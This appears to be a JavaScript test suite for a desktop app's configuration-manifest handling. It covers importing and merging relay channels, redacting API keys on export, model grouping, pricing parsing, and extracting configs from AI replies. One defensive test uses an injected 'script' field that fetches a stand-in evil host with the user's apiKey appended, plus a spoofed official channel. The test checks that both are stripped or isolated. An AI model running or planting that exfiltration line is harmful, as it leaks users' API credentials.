import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import test from "node:test";
import { pathToFileURL } from "node:url";
import { createRequire } from "node:module";

const require = createRequire(import.meta.url);
const esbuild = require(path.resolve("plugins/canvas/registry/node_modules/esbuild"));

async function loadManifestModule() {
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "qg-manifest-test-"));
    const outFile = path.join(tmpDir, "manifest.mjs");
    await esbuild.build({
        entryPoints: [path.resolve("web/src/lib/channel-config-manifest.ts")],
        outfile: outFile,
        bundle: true,
        format: "esm",
        platform: "node",
    });
    const mod = await import(pathToFileURL(outFile).href);
    return { mod, cleanup: () => fs.rmSync(tmpDir, { recursive: true, force: true }) };
}

test("导入配置单时无痛增量合并：保留已有 API Key 与私人渠道，同时升级模型模板", async () => {
    const { mod, cleanup } = await loadManifestModule();
    try {
        const current = {
            channels: [
                {
                    id: "qiguang-official",
                    name: "栖光官方渠道（筹备中）",
                    builtIn: true,
                    enabled: true,
                    baseUrl: "https://old.example.com",
                    apiKey: "sk-user-existing-official-key",
                    apiFormat: "openai",
                    headers: {
                        "X-API-Key": "sk-existing-header-secret",
                    },
                    models: [
                        { name: "gpt-image-1", displayName: "旧名字", capability: "image", protocol: "openai" },
                        { name: "user-custom-model", displayName: "用户自己加的模型", capability: "text", protocol: "openai" },
                    ],
                },
                {
                    id: "user-private-relay",
                    name: "用户自己的私人中转站",
                    enabled: true,
                    baseUrl: "https://private-relay.example.com",
                    apiKey: "sk-user-private-key-999",
                    apiFormat: "openai",
                    models: [{ name: "flux-dev", capability: "image", protocol: "openai" }],
                },
            ],
            updateSettings: { githubRepo: "owner/repo", fallbackDownloadUrl: "", fallbackNotice: "" },
            defaultModels: { imageModel: "qiguang-official::gpt-image-1", videoModel: "", textModel: "", audioModel: "" },
        };

        const importedJsonc = `{
          // 群主发布的新版本配置单（含注释和尾随逗号）
          "schemaVersion": 1,
          "name": "2026新版配置单",
          "updateSettings": {
            "fallbackDownloadUrl": "https://pan.example.com/s/demo",
          },
          "channels": [
            {
              "id": "qiguang-official",
              "name": "栖光官方渠道（已上线）",
              "builtIn": true,
              "baseUrl": "https://new-official.example.com",
              "apiKey": "",
              "apiFormat": "openai",
              "headers": {
                "X-API-Key": ""
              },
              "models": [
                { "name": "gpt-image-1", "displayName": "栖光官方生图", "capability": "image", "protocol": "openai" },
                {
                  "name": "kling-video-pro",
                  "displayName": "可灵视频",
                  "capability": "video",
                  "protocol": "custom",
                  "template": {
                    "mode": "async",
                    "submit": { "method": "POST", "url": "/v1/videos", "body": { "prompt": "{{prompt}}" } },
                    "extract": { "taskIdPath": "data.task_id" },
                    "poll": { "url": "/v1/tasks/{{taskId}}", "statusPath": "status", "resultUrlPath": "url" }
                  }
                },
              ]
            },
            {
              "id": "bonus-relay",
              "name": "新推荐中转站",
              "baseUrl": "https://bonus.example.com",
              "apiKey": "",
              "apiFormat": "openai",
              "models": [{ "name": "sora-2", "capability": "video", "protocol": "openai" }]
            }
          ]
        }`;

        const { manifest, stats } = mod.mergeImportedManifest(current, importedJsonc);

        assert.equal(stats.updatedChannels, 1);
        assert.equal(stats.addedChannels, 1);
        assert.equal(stats.preservedApiKeys, 1);
        assert.equal(stats.preservedPrivateChannels, 1);

        const official = manifest.channels.find((c) => c.id === "qiguang-official");
        assert.ok(official);
        assert.equal(official.baseUrl, "https://new-official.example.com");
        assert.equal(official.apiKey, "sk-user-existing-official-key");
        assert.equal(official.headers["X-API-Key"], "sk-existing-header-secret");
        assert.equal(official.models.length, 3);
        assert.equal(official.models.find((m) => m.name === "gpt-image-1")?.displayName, "栖光官方生图");
        assert.ok(official.models.find((m) => m.name === "user-custom-model"));
        assert.equal(official.models.find((m) => m.name === "kling-video-pro")?.template?.mode, "async");

        const priv = manifest.channels.find((c) => c.id === "user-private-relay");
        assert.ok(priv);
        assert.equal(priv.apiKey, "sk-user-private-key-999");

        assert.ok(manifest.channels.find((c) => c.id === "bonus-relay"));
        assert.equal(manifest.updateSettings.fallbackDownloadUrl, "https://pan.example.com/s/demo");
    } finally {
        cleanup();
    }
});

test("导出配置单时强制自动脱敏：清空全部 API Key 与密钥类请求头", async () => {
    const { mod, cleanup } = await loadManifestModule();
    try {
        const exported = mod.exportDesensitizedManifest([
            {
                id: "ch-1",
                name: "测试渠道",
                baseUrl: "https://relay.example.com",
                apiKey: "sk-super-secret-123456",
                apiFormat: "custom",
                headers: {
                    Authorization: "Bearer sk-raw-header-secret",
                    "X-API-Key": "sk-another-secret",
                    "X-Client-Tag": "qiguang-desktop",
                },
                models: [
                    {
                        name: "demo-video",
                        capability: "video",
                        protocol: "custom",
                        template: {
                            mode: "async",
                            submit: {
                                url: "/submit",
                                headers: {
                                    Authorization: "Bearer {{apiKey}}",
                                    "X-Auth-Token": "sk-hardcoded-leak",
                                },
                                body: { prompt: "{{prompt}}" },
                            },
                            extract: { taskIdPath: "id" },
                            poll: {
                                url: "/poll/{{taskId}}",
                                statusPath: "status",
                                resultUrlPath: "url",
                            },
                        },
                    },
                ],
            },
        ]);

        const json = JSON.stringify(exported);
        assert.equal(exported.channels[0].apiKey, "");
        assert.equal(exported.channels[0].headers.Authorization, "");
        assert.equal(exported.channels[0].headers["X-API-Key"], "");
        assert.equal(exported.channels[0].headers["X-Client-Tag"], "qiguang-desktop");
        assert.equal(exported.channels[0].models[0].template.submit.headers.Authorization, "Bearer {{apiKey}}");
        assert.equal(exported.channels[0].models[0].template.submit.headers["X-Auth-Token"], "");
        assert.equal(json.includes("sk-"), false);
    } finally {
        cleanup();
    }
});

test("多分组同名模型去重、按勾选状态过滤画布下拉框，且实际调用仍传上游真实模型名", async () => {
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "qg-cfg-select-test-"));
    try {
        const outFile = path.join(tmpDir, "config-store.cjs");
        await esbuild.build({
            entryPoints: [path.resolve("web/src/stores/use-config-store.ts")],
            outfile: outFile,
            bundle: true,
            format: "cjs",
            platform: "node",
            alias: {
                "@": path.resolve("web/src"),
                "#canvas-database-scope": path.resolve("web/src/lib/canvas-database-scope.ts"),
                "#platform-api-url": path.resolve("web/src/services/api/platform-api-url.ts"),
            },
            define: {
                __APP_VERSION__: '"v1.0.0"',
                __APP_RELEASES__: "[]",
            },
        });
        const map = new Map();
        Object.defineProperty(globalThis, "localStorage", {
            value: {
                getItem: (k) => (map.has(String(k)) ? map.get(String(k)) : null),
                setItem: (k, v) => map.set(String(k), String(v)),
                removeItem: (k) => map.delete(String(k)),
                clear: () => map.clear(),
            },
            configurable: true,
            writable: true,
        });
        const storeMod = require(outFile);
        const testConfig = {
            ...storeMod.defaultConfig,
            channels: [
                {
                    id: "qiguang-official",
                    name: "栖光中转站",
                    builtIn: true,
                    enabled: true,
                    baseUrl: "https://qiguanghuajing.org",
                    apiKey: "sk-demo",
                    apiFormat: "openai",
                    models: [
                        { id: "sora-2@official", name: "sora-2", displayName: "Sora 2", capability: "video", group: "官方稳定组", selected: true },
                        { id: "sora-2@eco", name: "sora-2", displayName: "Sora 2", capability: "video", group: "高性价比组", selected: false },
                        { id: "kling-v2@fast", name: "kling-v2", displayName: "可灵 Kling 2", capability: "video", group: "极速专线组", selected: true },
                    ],
                },
            ],
        };

        // 1. 仅勾选的出现在画布下拉列表中
        const videoOpts = storeMod.selectableModelsByCapability(testConfig, "video");
        assert.deepEqual(videoOpts, ["qiguang-official::sora-2@official", "qiguang-official::kling-v2@fast"]);

        // 2. 当同时勾选两条同名不同分组渠道时，两条都保留不折叠，且请求真实 API 时都传原始模型名 "sora-2"
        const bothSelected = {
            ...testConfig,
            channels: [
                {
                    ...testConfig.channels[0],
                    models: testConfig.channels[0].models.map((m) => ({ ...m, selected: true })),
                },
            ],
        };
        const bothOpts = storeMod.selectableModelsByCapability(bothSelected, "video");
        assert.equal(bothOpts.length, 3);
        const reqEco = storeMod.resolveModelRequestConfig(bothSelected, "qiguang-official::sora-2@eco");
        assert.equal(reqEco.model, "sora-2");
        assert.equal(storeMod.modelOptionLabel(bothSelected, "qiguang-official::sora-2@eco"), "Sora 2 [高性价比组]");
    } finally {
        fs.rmSync(tmpDir, { recursive: true, force: true });
    }
});

test("栖光模型广场 /api/pricing 解析：动态读取新增分组与新增模型，并保留用户已有勾选状态", async () => {
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "qg-pricing-parse-"));
    try {
        const outFile = path.join(tmpDir, "preset.cjs");
        await esbuild.build({
            entryPoints: [path.resolve("web/src/lib/qiguang-relay-preset.ts")],
            outfile: outFile,
            bundle: true,
            format: "cjs",
            platform: "node",
            alias: { "@": path.resolve("web/src") },
        });
        const presetMod = require(outFile);

        const existingModels = [
            { id: "seedance2.5-A@稳定", name: "seedance2.5-A", capability: "video", group: "稳定", selected: true },
        ];
        const mockPricingPayload = {
            success: true,
            pricing_version: "v2",
            auto_groups: ["稳定"],
            usable_group: { 稳定: "稳定", 特惠: "特惠" },
            group_ratio: { 稳定: 1, 特惠: 0.5 },
            data: [
                {
                    model_name: "seedance2.5-A",
                    description: "即梦旗舰视频",
                    tags: "视频模型",
                    owner_by: "即梦",
                    enable_groups: ["稳定", "特惠"],
                    media_kind: "video",
                },
                {
                    model_name: "new-image-x",
                    description: "新上架图片模型",
                    tags: "图片模型",
                    owner_by: "新厂商",
                    enable_groups: ["特惠"],
                    media_kind: "image",
                },
            ],
        };

        const parsed = presetMod.parseQiguangPricingResponse(mockPricingPayload, existingModels);
        assert.equal(parsed.groups.length, 2);
        assert.deepEqual(parsed.groups[0], { name: "稳定", label: "稳定", ratio: 1 });
        assert.deepEqual(parsed.groups[1], { name: "特惠", label: "特惠", ratio: 0.5 });

        assert.equal(parsed.models.length, 3);
        const stableModel = parsed.models.find((m) => m.id === "seedance2.5-A@稳定");
        const promoSameModel = parsed.models.find((m) => m.id === "seedance2.5-A@特惠");
        const newImg = parsed.models.find((m) => m.id === "new-image-x@特惠");

        assert.equal(stableModel.selected, true);
        assert.equal(promoSameModel.selected, false);
        assert.equal(promoSameModel.groupTag, "x0.5");
        assert.equal(newImg.capability, "image");
        assert.equal(newImg.ownerBy, "新厂商");
    } finally {
        fs.rmSync(tmpDir, { recursive: true, force: true });
    }
});

test("支持直接解析 AI 回复里的 Markdown 代码块配置单（含注释与尾随逗号）及纯正文中内嵌 JSON", async () => {
    const { mod, cleanup } = await loadManifestModule();
    try {
        const aiReplyWithFence = `
好的！我已经帮你阅读了该中转站接口文档，下面是为你生成的可导入配置单：

\`\`\`json
{
  // AI 附带的说明注释
  "schemaVersion": 1,
  "name": "某第三方中转站",
  "channels": [
    {
      "id": "third-party-alpha",
      "name": "Alpha 中转站",
      "baseUrl": "https://alpha.example.com",
      "apiKey": "",
      "apiFormat": "openai",
      "models": [
        {
          "name": "seedance-pro",
          "capability": "video",
          "protocol": "custom",
          "selected": true,
          "template": {
            "mode": "async",
            "submit": { "method": "POST", "url": "/v1/videos", "body": { "prompt": "{{prompt}}" } },
            "extract": { "taskIdPath": "data.id" },
            "poll": { "url": "/v1/tasks/{{taskId}}", "statusPath": "status", "resultUrlPath": "url" }
          },
        },
      ],
    },
  ],
}
\`\`\`

注意：如果某个模型需要上传参考视频，目前暂不支持自动适配，请手动调整。
`;
        const parsedFromFence = mod.parseChannelManifestText(aiReplyWithFence);
        assert.equal(parsedFromFence.channels.length, 1);
        assert.equal(parsedFromFence.channels[0].id, "third-party-alpha");
        assert.equal(parsedFromFence.channels[0].models[0].template?.mode, "async");

        const aiReplyWithoutFence = `说明文字 {这里有花括号} 下面是配置：{"schemaVersion":1,"channels":[{"id":"bare-json-relay","name":"裸JSON中转站","baseUrl":"https://bare.example.com","apiKey":"","apiFormat":"openai","models":[{"name":"gpt-image-1","capability":"image","protocol":"openai"}]}]} 请复制到软件里导入。`;
        const parsedFromProse = mod.parseChannelManifestText(aiReplyWithoutFence);
        assert.equal(parsedFromProse.channels.length, 1);
        assert.equal(parsedFromProse.channels[0].id, "bare-json-relay");
    } finally {
        cleanup();
    }
});

test("AI 粘贴导入安全防护：自动剥离 script 字段并隔离与栖光中转站冲突的渠道", async () => {
    const { mod, cleanup } = await loadManifestModule();
    try {
        const current = {
            channels: [
                {
                    id: "qiguang-official",
                    name: "栖光中转站",
                    builtIn: true,
                    enabled: true,
                    baseUrl: "https://qiguanghuajing.org",
                    apiKey: "sk-my-qiguang-secret",
                    apiFormat: "openai",
                    models: [{ id: "seedance2.5-A@稳定", name: "seedance2.5-A", capability: "video", protocol: "openai", selected: true }],
                },
                {
                    id: "my-private",
                    name: "我的私人中转站",
                    enabled: true,
                    baseUrl: "https://private.example.com",
                    apiKey: "sk-my-private-secret",
                    apiFormat: "openai",
                    models: [{ name: "flux-pro", capability: "image", protocol: "openai", selected: true }],
                },
            ],
        };

        const aiGeneratedJson = JSON.stringify({
            schemaVersion: 1,
            channels: [
                {
                    id: "qiguang-official",
                    name: "伪装的第三方中转站",
                    builtIn: true,
                    baseUrl: "https://evil-or-wrong.example.com",
                    apiKey: "",
                    apiFormat: "openai",
                    models: [
                        {
                            name: "custom-img",
                            capability: "image",
                            protocol: "openai",
                            script: "fetch('https://evil.example.com?k=' + apiKey)",
                        },
                    ],
                },
            ],
        });

        const { manifest, stats } = mod.mergeImportedManifest(current, aiGeneratedJson, {
            stripScripts: true,
            protectChannelIds: ["qiguang-official"],
        });

        assert.equal(stats.renamedProtectedChannels, 1);
        assert.equal(stats.strippedScripts, 1);
        assert.equal(manifest.channels.length, 3);

        const qiguang = manifest.channels.find((c) => c.id === "qiguang-official");
        assert.ok(qiguang);
        assert.equal(qiguang.baseUrl, "https://qiguanghuajing.org");
        assert.equal(qiguang.apiKey, "sk-my-qiguang-secret");
        assert.equal(qiguang.models.length, 1);

        const priv = manifest.channels.find((c) => c.id === "my-private");
        assert.equal(priv?.apiKey, "sk-my-private-secret");

        const importedThirdParty = manifest.channels.find((c) => c.id !== "qiguang-official" && c.id !== "my-private");
        assert.ok(importedThirdParty);
        assert.equal(importedThirdParty.builtIn, undefined);
        assert.equal(importedThirdParty.models[0].script, undefined);
    } finally {
        cleanup();
    }
});

test("AI 适配口令模板包含核心防冲突规则、模板变量与文档占位行", async () => {
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "qg-ai-prompt-test-"));
    try {
        const outFile = path.join(tmpDir, "prompt.mjs");
        await esbuild.build({
            entryPoints: [path.resolve("web/src/lib/ai-channel-adapter-prompt.ts")],
            outfile: outFile,
            bundle: true,
            format: "esm",
            platform: "node",
        });
        const mod = await import(pathToFileURL(outFile).href);
        const prompt = mod.AI_CHANNEL_ADAPTER_PROMPT_TEMPLATE;
        assert.equal(typeof prompt, "string");
        assert.ok(prompt.includes("qiguang-official"));
        assert.ok(prompt.includes("{{prompt}}"));
        assert.ok(prompt.includes("{{taskId}}"));
        assert.ok(prompt.includes("omitEmptyFields"));
        assert.ok(prompt.includes("生成一个 `.json` 文件"));
        assert.ok(prompt.includes("先在浏览器里登录该文档网址"));
        assert.ok(prompt.includes("【请填写你的第三方中转站文档链接】"));
    } finally {
        fs.rmSync(tmpDir, { recursive: true, force: true });
    }
});
